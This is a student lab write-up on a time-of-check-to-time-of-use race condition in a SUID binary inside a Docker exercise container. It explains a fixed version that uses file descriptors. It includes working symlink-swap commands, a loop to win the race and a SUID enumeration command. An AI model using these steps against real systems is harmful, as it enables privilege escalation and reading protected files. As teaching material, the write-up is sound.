# In-Class Task — TOCTOU Race Condition

## What is TOCTOU?
**Time Of Check To Time Of Use** — a race condition vulnerability where a program checks a condition at one point in time, then acts on it at a later point in time, assuming nothing changed in between.

```
CHECK (permission verified) → [VULNERABLE WINDOW] → USE (file opened)
                                      ↑
                               Attacker swaps here
```

## Setup
```bash
sudo docker run -it toctou

ls -l race        # -rwsr-xr-x (SUID set — runs as ROOT)
cat secret        # Permission denied — I'm a regular user
```

## The Exploit

### Why SUID matters
SUID (`-rwsr-xr-x`) means the binary runs as its owner (root), not as me (testing).  
Without SUID: even a successful race gives nothing — file opens as me → still denied.  
With SUID: root opens the file on my behalf → I get secret content.

### Step by step
```bash
# 1. Create symlink "flip" pointing to public (I can access public)
ln -sf public flip

# 2. Run vulnerable binary — it CHECKS if I can access "flip" (yes → public)
./race flip

# 3. During the vulnerable window (600-12,000 microseconds):
#    In another terminal — SWAP the symlink
ln -sf secret flip

# 4. Binary now OPENS "flip" as ROOT → flip → secret → prints SECRET INFORMATION
```

### Running in a loop to win the race
```bash
for i in {1..300}; do ./race flip; done | grep -B3 "SECRET"
```

## Vulnerable Window
- `race` (vulnerable): 600–12,000 microseconds — wide enough to win in a loop
- `race_safe` (fixed): 5–22 microseconds — effectively impossible to win

## Why race_safe is Safe
`race_safe` opens the file ONCE, gets a **file descriptor** (direct handle to the actual inode).  
All subsequent checks and reads use the descriptor — not the name.  
Changing what "flip" points to after the open has zero effect.

## Key Lesson
The vulnerability is the **gap between check and use** — two separate lookups of the same name.  
Fix: use file descriptors (not names) after the initial open. Make check + use atomic.

## Concepts Connected
- **Principle of Least Privilege** — SUID should only be set when strictly necessary
- **Reference Monitor** — the vulnerable binary failed "always invoked" — the check could be bypassed
- **Post-exploitation enumeration** — `find / -perm -4000` finds SUID binaries like this in real pen tests
